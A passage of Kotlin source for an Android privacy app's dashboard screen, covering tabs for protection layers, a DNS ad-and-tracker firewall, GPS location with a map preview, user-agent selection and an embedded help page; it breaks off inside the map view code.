package com.anon.privacy.ui.screens

import android.app.Activity
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.PowerManager
import android.provider.Settings
import android.webkit.WebView
import android.webkit.WebViewClient
import androidx.activity.compose.rememberLauncherForActivityResult
import androidx.activity.compose.BackHandler
import androidx.activity.result.contract.ActivityResultContracts
import androidx.compose.foundation.BorderStroke
import androidx.compose.foundation.background
import androidx.compose.foundation.clickable
import androidx.compose.foundation.isSystemInDarkTheme
import androidx.compose.foundation.layout.Arrangement
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.PaddingValues
import androidx.compose.foundation.layout.Row
import androidx.compose.foundation.layout.Spacer
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.fillMaxWidth
import androidx.compose.foundation.layout.height
import androidx.compose.foundation.layout.padding
import androidx.compose.foundation.layout.width
import androidx.compose.foundation.layout.size
import androidx.compose.foundation.lazy.LazyColumn
import androidx.compose.foundation.lazy.items
import androidx.compose.material.icons.Icons
import androidx.compose.material.icons.filled.ArrowForward
import androidx.compose.material.icons.filled.Dns
import androidx.compose.material.icons.filled.Fingerprint
import androidx.compose.material.icons.filled.Help
import androidx.compose.material.icons.filled.LocationOn
import androidx.compose.material.icons.automirrored.filled.ArrowBack
import androidx.compose.material.icons.automirrored.filled.Logout
import androidx.compose.material.icons.filled.Notifications
import androidx.compose.material.icons.filled.Person
import androidx.compose.material.icons.filled.Security
import androidx.compose.material.icons.filled.Settings
import androidx.compose.material.icons.filled.Shield
import androidx.compose.material.icons.filled.VpnKey
import androidx.compose.material3.AssistChip
import androidx.compose.material3.Button
import androidx.compose.material3.Card
import androidx.compose.material3.CardDefaults
import androidx.compose.material3.Checkbox
import androidx.compose.material3.CircularProgressIndicator
import androidx.compose.material3.ExperimentalMaterial3Api
import androidx.compose.material3.Icon
import androidx.compose.material3.IconButton
import androidx.compose.material3.ListItem
import androidx.compose.material3.MaterialTheme
import androidx.compose.material3.NavigationBar
import androidx.compose.material3.NavigationBarItem
import androidx.compose.material3.OutlinedTextField
import androidx.compose.material3.Scaffold
import androidx.compose.material3.Switch
import androidx.compose.material3.Text
import androidx.compose.material3.TextButton
import androidx.compose.material3.TopAppBar
import com.anon.privacy.data.FINGERPRINT_KEY
import com.anon.privacy.data.FIREWALL_KEY
import com.anon.privacy.data.LOCATION_KEY
import com.anon.privacy.data.PROXY_KEY
import com.anon.privacy.data.SavedGpsLocation
import com.anon.privacy.data.SavedUserAgent
import com.anon.privacy.data.ThemeMode
import com.anon.privacy.firewall.FilterListStatus
import com.anon.privacy.location.AddressSearchResult
import com.anon.privacy.service.FirewallController
import androidx.compose.material3.SingleChoiceSegmentedButtonRow
import androidx.compose.material3.SegmentedButtonDefaults
import androidx.compose.material3.SegmentedButton
import androidx.compose.material3.TopAppBarDefaults
import androidx.compose.runtime.Composable
import androidx.compose.runtime.LaunchedEffect
import androidx.compose.runtime.collectAsState
import androidx.compose.runtime.getValue
import androidx.compose.runtime.remember
import androidx.compose.runtime.mutableStateOf
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.graphics.vector.ImageVector
import androidx.compose.ui.platform.LocalContext
import androidx.compose.ui.unit.dp
import androidx.compose.ui.viewinterop.AndroidView
import android.webkit.WebResourceError
import android.webkit.WebResourceRequest
import android.webkit.WebView
import android.webkit.WebViewClient
import androidx.hilt.navigation.compose.hiltViewModel
import com.anon.privacy.data.PROTECTION_KEYS
import com.anon.privacy.ui.viewmodel.AddressSearchUiState
import com.anon.privacy.ui.viewmodel.CUSTOM_USER_AGENT_ID
import com.anon.privacy.ui.viewmodel.DashboardViewModel
import com.anon.privacy.ui.viewmodel.GpsPoint
import com.anon.privacy.ui.viewmodel.USER_AGENT_PRESETS
import java.text.DateFormat
import java.util.Date

private data class LayerSpec(
    val key: String,
    val title: String,
    val subtitle: String,
    val icon: ImageVector,
)

private val Layers = listOf(
    LayerSpec(
        FINGERPRINT_KEY,
        "Fingerprint mask",
        "Choose a browser user agent in the Fingerprint tab",
        Icons.Default.Fingerprint,
    ),
    LayerSpec(
        PROXY_KEY,
        "Proxy path",
        "Route traffic through a random online proxy node",
        Icons.Default.VpnKey,
    ),
    LayerSpec(
        LOCATION_KEY,
        "GPS location",
        "Preview a saved location or your actual location",
        Icons.Default.LocationOn,
    ),
    LayerSpec("agent", "Agent loop", "Background protection agent", Icons.Default.Security),
    LayerSpec(
        FIREWALL_KEY,
        "Firewall",
        "Filter device DNS traffic with EasyList and EasyPrivacy",
        Icons.Default.Dns,
    ),
)

@OptIn(ExperimentalMaterial3Api::class)
@Composable
fun DashboardScreen(
    viewModel: DashboardViewModel = hiltViewModel(),
) {
    val scheme = MaterialTheme.colorScheme
    val type = MaterialTheme.typography
    val tab by viewModel.selectedTab.collectAsState()
    val protection by viewModel.protectionState.collectAsState()
    val agentStatus by viewModel.agentStatus.collectAsState()
    val user by viewModel.currentUser.collectAsState()
    val firewallState by viewModel.firewallState.collectAsState()
    val filterListStatus by viewModel.filterListStatus.collectAsState()
    val savedGpsLocation by viewModel.savedGpsLocation.collectAsState()
    val actualGpsLocation by viewModel.actualGpsLocation.collectAsState()
    val addressSearch by viewModel.addressSearch.collectAsState()
    val savedUserAgent by viewModel.savedUserAgent.collectAsState()
    val selectedUserAgentId by viewModel.selectedUserAgentId.collectAsState()
    val customUserAgent by viewModel.customUserAgent.collectAsState()
    val userAgentError by viewModel.userAgentError.collectAsState()
    val locationPermissionGranted by viewModel.locationPermissionGranted.collectAsState()
    val fingerprintFileAccessGranted by viewModel.fingerprintFileAccessGranted.collectAsState()
    val context = LocalContext.current
    val themeMode by viewModel.themeMode.collectAsState()
    val systemDark = isSystemInDarkTheme()
    val helpDark = when (themeMode) {
        ThemeMode.LIGHT -> false
        ThemeMode.DARK -> true
        ThemeMode.SYSTEM -> systemDark
    }
    val helpLoadFailed = remember { mutableStateOf(false) }
    // Hoisted so the embedded help chat keeps its state (history, scroll,
    // conversation) across tab switches instead of reloading each visit.
    val helpWebView = remember {
        WebView(context).apply {
            settings.javaScriptEnabled = true
            settings.domStorageEnabled = true
            setBackgroundColor(android.graphics.Color.TRANSPARENT)
            webViewClient = object : WebViewClient() {
                override fun onPageFinished(view: WebView?, url: String?) {
                    helpLoadFailed.value = false
                }

                override fun onReceivedError(
                    view: WebView?,
                    request: WebResourceRequest?,
                    error: WebResourceError?,
                ) {
                    if (request?.isForMainFrame == true) {
                        helpLoadFailed.value = true
                    }
                }
            }
            loadUrl("https://www.anonapp.online/help?theme=${if (helpDark) "dark" else "light"}")
        }
    }
    LaunchedEffect(helpDark) {
        val url = "https://www.anonapp.online/help?theme=${if (helpDark) "dark" else "light"}"
        if (helpWebView.url != url) {
            helpLoadFailed.value = false
            helpWebView.loadUrl(url)
        }
    }
    val firewallEnabled = protection[FIREWALL_KEY]
    val locationEnabled = protection[LOCATION_KEY]
    val fingerprintEnabled = protection[FINGERPRINT_KEY]
    val proxyEnabled = protection[PROXY_KEY]

    val vpnPermissionLauncher = rememberLauncherForActivityResult(
        contract = ActivityResultContracts.StartActivityForResult(),
    ) { result ->
        viewModel.onVpnPermissionResult(result.resultCode == Activity.RESULT_OK)
    }

    val appSettingsLauncher = rememberLauncherForActivityResult(
        contract = ActivityResultContracts.StartActivityForResult(),
    ) {
        viewModel.refreshLocationPermission()
        viewModel.refreshFingerprintFilePermission()
        viewModel.refreshActualLocation()
    }

    val storagePermissionLauncher = rememberLauncherForActivityResult(
        contract = ActivityResultContracts.RequestPermission(),
    ) {
        viewModel.refreshFingerprintFilePermission()
    }

    fun openAppDetailsSettings() {
        appSettingsLauncher.launch(
            Intent(
                Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                Uri.parse("package:${context.packageName}"),
            )
        )
    }

    fun openFingerprintFileAccessSettings() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            appSettingsLauncher.launch(
                Intent(
                    Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION,
                    Uri.parse("package:${context.packageName}"),
                )
            )
        } else if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            openAppDetailsSettings()
        } else {
            storagePermissionLauncher.launch(android.Manifest.permission.WRITE_EXTERNAL_STORAGE)
        }
    }

    LaunchedEffect(firewallEnabled, locationEnabled, fingerprintEnabled, tab) {
        if ((!firewallEnabled && tab == DashboardViewModel.TAB_FIREWALL) ||
            (!locationEnabled && tab == DashboardViewModel.TAB_GPS) ||
            (!fingerprintEnabled && tab == DashboardViewModel.TAB_FINGERPRINT)
        ) {
            viewModel.setTab(DashboardViewModel.TAB_SHIELD)
        }
    }

    val showBackButton = tab == DashboardViewModel.TAB_FIREWALL ||
        tab == DashboardViewModel.TAB_GPS ||
        tab == DashboardViewModel.TAB_FINGERPRINT ||
        tab == DashboardViewModel.TAB_PROXY

    Scaffold(
        containerColor = scheme.background,
        topBar = {
            TopAppBar(
                navigationIcon = {
                    if (showBackButton) {
                        IconButton(onClick = { viewModel.setTab(DashboardViewModel.TAB_SHIELD) }) {
                            Icon(
                                Icons.AutoMirrored.Filled.ArrowBack,
                                contentDescription = "Go back to Shield",
                            )
                        }
                    }
                },
                title = {
                    Column {
                        Text(
                            text = user?.email ?: "Anon Privacy",
                            style = type.titleMedium,
                        )
                        Text(
                            text = "Agent: $agentStatus",
                            style = type.labelSmall,
                            color = scheme.onSurfaceVariant,
                        )
                    }
                },
                actions = {
                    AssistChip(
                        onClick = { },
                        label = {
                            Text("${protection.score()}/${PROTECTION_KEYS.size} layers")
                        },
                        leadingIcon = {
                            Icon(Icons.Default.Shield, contentDescription = null, modifier = Modifier.size(18.dp))
                        },
                    )
                },
                colors = TopAppBarDefaults.topAppBarColors(
                    containerColor = scheme.surface,
                    titleContentColor = scheme.onSurface,
                ),
            )
        },
        bottomBar = {
            NavigationBar(containerColor = scheme.surface) {
                NavigationBarItem(
                    selected = tab == DashboardViewModel.TAB_SHIELD,
                    onClick = { viewModel.setTab(DashboardViewModel.TAB_SHIELD) },
                    icon = { Icon(Icons.Default.Shield, contentDescription = "Shield") },
                    label = { Text("Shield") },
                )
                NavigationBarItem(
                    selected = tab == DashboardViewModel.TAB_SETTINGS,
                    onClick = { viewModel.setTab(DashboardViewModel.TAB_SETTINGS) },
                    icon = { Icon(Icons.Default.Settings, contentDescription = "Settings") },
                    label = { Text("Settings") },
                )
                NavigationBarItem(
                    selected = tab == DashboardViewModel.TAB_HELP,
                    onClick = { viewModel.setTab(DashboardViewModel.TAB_HELP) },
                    icon = { Icon(Icons.Default.Help, contentDescription = "Help") },
                    label = { Text("Help") },
                )
            }
        },
    ) { padding ->
        when (tab) {
            DashboardViewModel.TAB_SHIELD -> ShieldTab(
                padding = padding,
                protection = protection,
                onToggle = viewModel::onProtectionToggle,
                onOpenLayer = { key ->
                    when (key) {
                        FIREWALL_KEY -> viewModel.setTab(DashboardViewModel.TAB_FIREWALL)
                        LOCATION_KEY -> viewModel.setTab(DashboardViewModel.TAB_GPS)
                        FINGERPRINT_KEY -> viewModel.setTab(DashboardViewModel.TAB_FINGERPRINT)
                        PROXY_KEY -> viewModel.setTab(DashboardViewModel.TAB_PROXY)
                    }
                },
            )
            DashboardViewModel.TAB_FIREWALL -> FirewallTab(
                padding = padding,
                enabled = firewallEnabled,
                state = firewallState,
                lists = filterListStatus,
                onToggleFirewall = { enabled ->
                    viewModel.onProtectionToggle(FIREWALL_KEY, enabled)
                },
                onGrantPermission = {
                    val intent = viewModel.firewallPermissionIntent()
                    if (intent == null) {
                        viewModel.onVpnPermissionResult(true)
                    } else {
                        vpnPermissionLauncher.launch(intent)
                    }
                },
                onStart = viewModel::startFirewall,
                onUpdateLists = { viewModel.refreshFilterLists(force = true) },
                onOpenShield = { viewModel.setTab(DashboardViewModel.TAB_SHIELD) },
            )
            DashboardViewModel.TAB_GPS -> GpsTab(
                padding = padding,
                enabled = locationEnabled,
                locationPermissionGranted = locationPermissionGranted,
                savedLocation = savedGpsLocation,
                actualLocation = actualGpsLocation,
                searchState = addressSearch,
                onRefreshActualLocation = viewModel::refreshActualLocation,
                onQueryChange = viewModel::updateAddressQuery,
                onSearch = viewModel::searchAddresses,
                onSelectAddress = viewModel::selectAddress,
                onClearSavedLocation = viewModel::clearSavedGpsLocation,
                onOpenLocationPermissionSettings = { openAppDetailsSettings() },
                onOpenShield = { viewModel.setTab(DashboardViewModel.TAB_SHIELD) },
            )
            DashboardViewModel.TAB_FINGERPRINT -> FingerprintTab(
                padding = padding,
                enabled = fingerprintEnabled,
                fileAccessPermissionGranted = fingerprintFileAccessGranted,
                savedUserAgent = savedUserAgent,
                selectedUserAgentId = selectedUserAgentId,
                customUserAgent = customUserAgent,
                error = userAgentError,
                onSelectPreset = viewModel::selectUserAgentPreset,
                onCustomUserAgentChange = viewModel::updateCustomUserAgent,
                onSave = viewModel::saveUserAgentSelection,
                onClear = viewModel::clearUserAgentSelection,
                onOpenFileAccessSettings = { openFingerprintFileAccessSettings() },
                onOpenShield = { viewModel.setTab(DashboardViewModel.TAB_SHIELD) },
            )
            DashboardViewModel.TAB_PROXY -> ProxyTab(
                padding = padding,
                enabled = proxyEnabled,
                onOpenShield = { viewModel.setTab(DashboardViewModel.TAB_SHIELD) },
            )
            DashboardViewModel.TAB_HELP -> HelpTab(
                padding = padding,
                webView = helpWebView,
                failed = helpLoadFailed.value,
                onRetry = {
                    helpLoadFailed.value = false
                    helpWebView.reload()
                },
                onBackToShield = { viewModel.setTab(DashboardViewModel.TAB_SHIELD) },
            )
            else -> SettingsTab(
                padding = padding,
                viewModel = viewModel,
                onLogout = {
                    viewModel.logout()
                    // activity will re-gate on next cold start; clear nav by process restart path
                },
            )
        }
    }
}

@Composable
private fun HelpTab(
    padding: PaddingValues,
    webView: WebView,
    failed: Boolean,
    onRetry: () -> Unit,
    onBackToShield: () -> Unit,
) {
    val scheme = MaterialTheme.colorScheme

    BackHandler {
        if (webView.canGoBack()) {
            webView.goBack()
        } else {
            onBackToShield()
        }
    }

    Column(
        modifier = Modifier
            .fillMaxSize()
            .padding(padding)
            .background(scheme.background),
    ) {
        AndroidView(
            factory = { webView },
            modifier = Modifier
                .weight(1f)
                .fillMaxWidth(),
        )
        if (failed) {
            TextButton(onClick = onRetry, modifier = Modifier.padding(12.dp)) {
                Text("Couldn't load help — tap to retry")
            }
        }
    }
}

@Composable
private fun ShieldTab(
    padding: PaddingValues,
    protection: com.anon.privacy.data.ProtectionState,
    onToggle: (String, Boolean) -> Unit,
    onOpenLayer: (String) -> Unit,
) {
    val scheme = MaterialTheme.colorScheme
    val type = MaterialTheme.typography
    val destinationKeys = setOf(FIREWALL_KEY, LOCATION_KEY, FINGERPRINT_KEY, PROXY_KEY)

    LazyColumn(
        modifier = Modifier
            .fillMaxSize()
            .padding(padding),
        contentPadding = PaddingValues(16.dp),
        verticalArrangement = Arrangement.spacedBy(12.dp),
    ) {
        item {
            Card(
                colors = CardDefaults.cardColors(containerColor = scheme.primaryContainer),
                modifier = Modifier.fillMaxWidth(),
            ) {
                Column(
                    modifier = Modifier
                        .fillMaxWidth()
                        .padding(20.dp),
                    horizontalAlignment = Alignment.CenterHorizontally,
                ) {
                    Icon(
                        imageVector = Icons.Default.Shield,
                        contentDescription = null,
                        modifier = Modifier.size(56.dp),
                        tint = scheme.onPrimaryContainer,
                    )
                    Spacer(Modifier.height(8.dp))
                    Text(
                        text = "${protection.score()} / ${PROTECTION_KEYS.size} layers on",
                        style = type.titleLarge,
                        color = scheme.onPrimaryContainer,
                    )
                    Text(
                        text = if (protection.allOn()) "Full protection active" else "Some layers offline",
                        style = type.bodyMedium,
                        color = scheme.onPrimaryContainer.copy(alpha = 0.85f),
                    )
                }
            }
        }

        items(Layers) { layer ->
            val enabled = protection[layer.key]
            val hasDestination = layer.key in destinationKeys
            val canOpen = enabled && hasDestination
            Card(
                colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant),
                border = if (canOpen) {
                    BorderStroke(1.dp, scheme.primary.copy(alpha = 0.45f))
                } else {
                    null
                },
                modifier = Modifier
                    .fillMaxWidth()
                    .clickable(enabled = canOpen) { onOpenLayer(layer.key) },
            ) {
                ListItem(
                    headlineContent = { Text(layer.title, style = type.titleMedium) },
                    supportingContent = {
                        Text(
                            text = if (canOpen) {
                                "${layer.subtitle} · Tap to open"
                            } else {
                                layer.subtitle
                            },
                            style = type.bodyMedium,
                            color = if (canOpen) {
                                scheme.onSurface
                            } else {
                                scheme.onSurfaceVariant
                            },
                        )
                    },
                    leadingContent = {
                        Icon(
                            layer.icon,
                            contentDescription = null,
                            tint = if (canOpen) scheme.primary else scheme.onSurfaceVariant,
                        )
                    },
                    trailingContent = {
                        Row(verticalAlignment = Alignment.CenterVertically) {
                            Switch(
                                checked = enabled,
                                onCheckedChange = { onToggle(layer.key, it) },
                            )
                            if (canOpen) {
                                Spacer(Modifier.width(4.dp))
                                Icon(
                                    Icons.Default.ArrowForward,
                                    contentDescription = "Open ${layer.title}",
                                    tint = scheme.primary,
                                    modifier = Modifier.size(20.dp),
                                )
                            }
                        }
                    },
                )
            }
        }
    }
}

@Composable
private fun FirewallTab(
    padding: PaddingValues,
    enabled: Boolean,
    state: FirewallController.State,
    lists: FilterListStatus,
    onToggleFirewall: (Boolean) -> Unit,
    onGrantPermission: () -> Unit,
    onStart: () -> Unit,
    onUpdateLists: () -> Unit,
    onOpenShield: () -> Unit,
) {
    val scheme = MaterialTheme.colorScheme
    val type = MaterialTheme.typography
    val heroContainer = if (state.active) scheme.primaryContainer else scheme.surfaceVariant
    val heroContent = if (state.active) scheme.onPrimaryContainer else scheme.onSurfaceVariant

    val statusTitle = when {
        !enabled -> "Firewall off"
        state.active -> "Firewall active"
        state.status == FirewallController.Status.STARTING -> "Starting firewall"
        state.status == FirewallController.Status.PERMISSION_REQUIRED -> "VPN permission needed"
        state.status == FirewallController.Status.ERROR -> "Firewall needs attention"
        else -> "Firewall stopped"
    }
    val statusMessage = when {
        !enabled -> "Turn on Firewall in Shield to filter device DNS traffic with EasyList and EasyPrivacy."
        state.active -> "Filtering device DNS traffic with EasyList and EasyPrivacy."
        state.status == FirewallController.Status.STARTING -> "Establishing the local VPN tunnel…"
        state.status == FirewallController.Status.PERMISSION_REQUIRED ->
            state.message ?: "Android VPN permission is required to filter DNS traffic."
        state.status == FirewallController.Status.ERROR ->
            state.message ?: "The firewall tunnel stopped unexpectedly."
        else -> "The Firewall layer is on, but the local tunnel is not running."
    }

    LazyColumn(
        modifier = Modifier
            .fillMaxSize()
            .padding(padding),
        contentPadding = PaddingValues(16.dp),
        verticalArrangement = Arrangement.spacedBy(8.dp),
    ) {
        item {
            Card(
                colors = CardDefaults.cardColors(containerColor = heroContainer),
                modifier = Modifier.fillMaxWidth(),
            ) {
                Column(
                    modifier = Modifier
                        .fillMaxWidth()
                        .padding(20.dp),
                    horizontalAlignment = Alignment.CenterHorizontally,
                ) {
                    Icon(
                        imageVector = Icons.Default.Shield,
                        contentDescription = null,
                        modifier = Modifier.size(56.dp),
                        tint = heroContent,
                    )
                    Spacer(Modifier.height(8.dp))
                    Text(statusTitle, style = type.titleLarge, color = heroContent)
                    Text(
                        text = statusMessage,
                        style = type.bodyMedium,
                        color = heroContent.copy(alpha = 0.85f),
                    )
                }
            }
        }

        item {
            Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                ListItem(
                    headlineContent = { Text("Firewall", style = type.titleMedium) },
                    supportingContent = {
                        Text(
                            "EasyList + EasyPrivacy DNS filtering for device traffic",
                            style = type.bodyMedium,
                        )
                    },
                    leadingContent = {
                        Icon(Icons.Default.Dns, contentDescription = null, tint = scheme.primary)
                    },
                    trailingContent = {
                        Switch(checked = enabled, onCheckedChange = onToggleFirewall)
                    },
                )
            }
        }

        if (!enabled ||
            state.status == FirewallController.Status.PERMISSION_REQUIRED ||
            state.status == FirewallController.Status.STOPPED ||
            state.status == FirewallController.Status.STARTING ||
            state.status == FirewallController.Status.ERROR
        ) {
            item {
                Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                    Column(
                        modifier = Modifier
                            .fillMaxWidth()
                            .padding(16.dp),
                    ) {
                        Text(
                            text = when {
                                !enabled -> "Enable the Firewall layer"
                                state.status == FirewallController.Status.PERMISSION_REQUIRED ->
                                    "Android controls VPN access"
                                state.status == FirewallController.Status.STARTING ->
                                    "Starting the tunnel"
                                state.status == FirewallController.Status.ERROR ->
                                    "Restart the firewall"
                                else -> "Start filtering"
                            },
                            style = type.titleMedium,
                        )
                        Spacer(Modifier.height(12.dp))
                        when {
                            !enabled -> Button(
                                onClick = onOpenShield,
                                modifier = Modifier.fillMaxWidth(),
                            ) {
                                Text("Open Shield")
                            }
                            state.status == FirewallController.Status.PERMISSION_REQUIRED -> Button(
                                onClick = onGrantPermission,
                                modifier = Modifier.fillMaxWidth(),
                            ) {
                                Text("Grant VPN permission")
                            }
                            state.status == FirewallController.Status.ERROR -> Button(
                                onClick = onStart,
                                modifier = Modifier.fillMaxWidth(),
                            ) {
                                Text("Retry firewall")
                            }
                            state.status == FirewallController.Status.STOPPED -> Button(
                                onClick = onStart,
                                modifier = Modifier.fillMaxWidth(),
                            ) {
                                Text("Start firewall")
                            }
                            state.status == FirewallController.Status.STARTING -> Button(
                                onClick = {},
                                enabled = false,
                                modifier = Modifier.fillMaxWidth(),
                            ) {
                                CircularProgressIndicator(
                                    modifier = Modifier.size(18.dp),
                                    strokeWidth = 2.dp,
                                )
                                Spacer(Modifier.width(8.dp))
                                Text("Starting…")
                            }
                        }
                    }
                }
            }
        }

        item {
            Spacer(Modifier.height(4.dp))
            Text("Activity", style = type.titleMedium, color = scheme.primary)
        }
        item {
            Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                Column {
                    ListItem(
                        headlineContent = { Text("Blocked lookups", style = type.titleMedium) },
                        supportingContent = { Text(state.blocked.toString(), style = type.bodyMedium) },
                        leadingContent = {
                            Icon(Icons.Default.Dns, contentDescription = null, tint = scheme.primary)
                        },
                    )
                    ListItem(
                        headlineContent = { Text("Allowed lookups", style = type.titleMedium) },
                        supportingContent = { Text(state.allowed.toString(), style = type.bodyMedium) },
                        leadingContent = {
                            Icon(Icons.Default.Security, contentDescription = null, tint = scheme.primary)
                        },
                    )
                }
            }
        }

        item {
            Spacer(Modifier.height(4.dp))
            Text("Filter lists", style = type.titleMedium, color = scheme.primary)
        }
        item {
            Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                Column {
                    ListItem(
                        headlineContent = { Text("EasyList", style = type.titleMedium) },
                        supportingContent = {
                            Text(
                                if (lists.adsCount == 0 && lists.adsUpdatedAt == null) {
                                    "Not downloaded yet"
                                } else {
                                    "${lists.adsCount} domains · Updated ${formatFilterUpdated(lists.adsUpdatedAt)}"
                                },
                                style = type.bodyMedium,
                            )
                        },
                        leadingContent = {
                            Icon(Icons.Default.Dns, contentDescription = null, tint = scheme.primary)
                        },
                    )
                    ListItem(
                        headlineContent = { Text("EasyPrivacy", style = type.titleMedium) },
                        supportingContent = {
                            Text(
                                if (lists.trackerCount == 0 && lists.trackersUpdatedAt == null) {
                                    "Not downloaded yet"
                                } else {
                                    "${lists.trackerCount} domains · Updated ${formatFilterUpdated(lists.trackersUpdatedAt)}"
                                },
                                style = type.bodyMedium,
                            )
                        },
                        leadingContent = {
                            Icon(Icons.Default.Security, contentDescription = null, tint = scheme.primary)
                        },
                    )

                    lists.error?.let { error ->
                        Text(
                            text = error,
                            style = type.bodyMedium,
                            color = scheme.error,
                            modifier = Modifier.padding(horizontal = 16.dp, vertical = 8.dp),
                        )
                    }

                    Button(
                        onClick = onUpdateLists,
                        enabled = !lists.updating,
                        modifier = Modifier
                            .fillMaxWidth()
                            .padding(horizontal = 16.dp, vertical = 12.dp),
                    ) {
                        if (lists.updating) {
                            CircularProgressIndicator(
                                modifier = Modifier.size(18.dp),
                                strokeWidth = 2.dp,
                            )
                            Spacer(Modifier.width(8.dp))
                            Text("Updating lists…")
                        } else {
                            Text("Update filter lists")
                        }
                    }
                }
            }
        }

        item {
            Spacer(Modifier.height(4.dp))
            Text("Recently blocked", style = type.titleMedium, color = scheme.primary)
        }

        if (state.recentBlocked.isEmpty()) {
            item {
                Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                    Text(
                        text = "No blocked lookups yet",
                        style = type.bodyMedium,
                        color = scheme.onSurfaceVariant,
                        modifier = Modifier
                            .fillMaxWidth()
                            .padding(16.dp),
                    )
                }
            }
        } else {
            items(state.recentBlocked, key = { host -> host }) { host ->
                Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                    ListItem(
                        headlineContent = { Text(host, style = type.titleMedium) },
                        supportingContent = {
                            Text("Blocked by firewall", style = type.bodyMedium)
                        },
                        leadingContent = {
                            Icon(Icons.Default.Dns, contentDescription = null, tint = scheme.primary)
                        },
                    )
                }
            }
        }

        item {
            Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                Text(
                    text = "EasyList and EasyPrivacy rules are applied to DNS lookups from apps on this device.",
                    style = type.bodyMedium,
                    color = scheme.onSurfaceVariant,
                    modifier = Modifier.padding(16.dp),
                )
            }
        }
    }
}

private fun formatFilterUpdated(timestamp: Long?): String =
    timestamp?.let {
        DateFormat.getDateTimeInstance(DateFormat.MEDIUM, DateFormat.SHORT).format(Date(it))
    } ?: "Not downloaded yet"

@Composable
private fun GpsTab(
    padding: PaddingValues,
    enabled: Boolean,
    locationPermissionGranted: Boolean,
    savedLocation: SavedGpsLocation?,
    actualLocation: GpsPoint?,
    searchState: AddressSearchUiState,
    onRefreshActualLocation: () -> Unit,
    onQueryChange: (String) -> Unit,
    onSearch: () -> Unit,
    onSelectAddress: (AddressSearchResult) -> Unit,
    onClearSavedLocation: () -> Unit,
    onOpenLocationPermissionSettings: () -> Unit,
    onOpenShield: () -> Unit,
) {
    val scheme = MaterialTheme.colorScheme
    val type = MaterialTheme.typography
    val savedPoint = savedLocation?.let {
        GpsPoint(latitude = it.latitude, longitude = it.longitude)
    }
    val showingSaved = enabled && savedLocation != null
    val displayPoint = if (showingSaved) savedPoint else actualLocation
    val mapUrl = remember(displayPoint) {
        displayPoint?.let { point ->
            val delta = 0.01
            val bbox =
                "${point.longitude - delta},${point.latitude - delta}," +
                    "${point.longitude + delta},${point.latitude + delta}"
            "https://www.openstreetmap.org/export/embed.html?" +
                "bbox=$bbox&layer=mapnik&marker=${point.latitude},${point.longitude}"
        }
    }

    val statusTitle = when {
        showingSaved -> "Saved GPS location active"
        actualLocation != null -> "Showing your actual location"
        else -> "Location unavailable"
    }
    val statusMessage = when {
        showingSaved ->
            savedLocation?.label?.takeIf { it.isNotBlank() }
                ?: "Showing your saved GPS location on the map."
        actualLocation != null ->
            "No saved GPS location is active. This map is showing your current actual location."
        else ->
            "Enable device location and grant location permission to see your current location."
    }

    LaunchedEffect(Unit) { onRefreshActualLocation() }

    LazyColumn(
        modifier = Modifier
            .fillMaxSize()
            .padding(padding),
        contentPadding = PaddingValues(16.dp),
        verticalArrangement = Arrangement.spacedBy(8.dp),
    ) {
        item {
            val container = if (showingSaved) scheme.primaryContainer else scheme.surfaceVariant
            val content = if (showingSaved) scheme.onPrimaryContainer else scheme.onSurfaceVariant
            Card(
                colors = CardDefaults.cardColors(containerColor = container),
                modifier = Modifier.fillMaxWidth(),
            ) {
                Column(
                    modifier = Modifier
                        .fillMaxWidth()
                        .padding(20.dp),
                    horizontalAlignment = Alignment.CenterHorizontally,
                ) {
                    Icon(
                        imageVector = Icons.Default.LocationOn,
                        contentDescription = null,
                        modifier = Modifier.size(56.dp),
                        tint = content,
                    )
                    Spacer(Modifier.height(8.dp))
                    Text(statusTitle, style = type.titleLarge, color = content)
                    Text(
                        text = statusMessage,
                        style = type.bodyMedium,
                        color = content.copy(alpha = 0.85f),
                    )
                }
            }
        }

        if (!enabled) {
            item {
                Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                    Column(
                        modifier = Modifier
                            .fillMaxWidth()
                            .padding(16.dp),
                    ) {
                        Text(
                            "Turn on GPS location in Shield to use this tab.",
                            style = type.bodyMedium,
                        )
                        Spacer(Modifier.height(12.dp))
                        Button(
                            onClick = onOpenShield,
                            modifier = Modifier.fillMaxWidth(),
                        ) {
                            Text("Open Shield")
                        }
                    }
                }
            }
        }

        if (!locationPermissionGranted) {
            item {
                Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                    Column(
                        modifier = Modifier
                            .fillMaxWidth()
                            .padding(16.dp),
                    ) {
                        Text("Location permission needed", style = type.titleMedium)
                        Spacer(Modifier.height(8.dp))
                        Text(
                            text = "Anon Privacy needs GPS/location permission to read your current position and show your actual location on this map. A saved location can still be displayed without it, but actual-location mode requires permission.",
                            style = type.bodyMedium,
                            color = scheme.onSurfaceVariant,
                        )
                        Spacer(Modifier.height(12.dp))
                        Button(
                            onClick = onOpenLocationPermissionSettings,
                            modifier = Modifier.fillMaxWidth(),
                        ) {
                            Text("Open device settings")
                        }
                    }
                }
            }
        }

        item {
            Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                Column {
                    val point = displayPoint
                    val url = mapUrl
                    if (point == null || url == null) {
                        Text(
                            text = "Map unavailable until a location is available.",
                            style = type.bodyMedium,
                            color = scheme.onSurfaceVariant,
                            modifier = Modifier.padding(16.dp),
                        )
                    } else {
                        AndroidView(
                            factory = { context ->
                                WebView(context).apply {
                                    settings.javaScriptEnabled = true
                                    settings.domStorageEnabled = true
                                    webViewClient = WebViewClient()
                                    tag = url
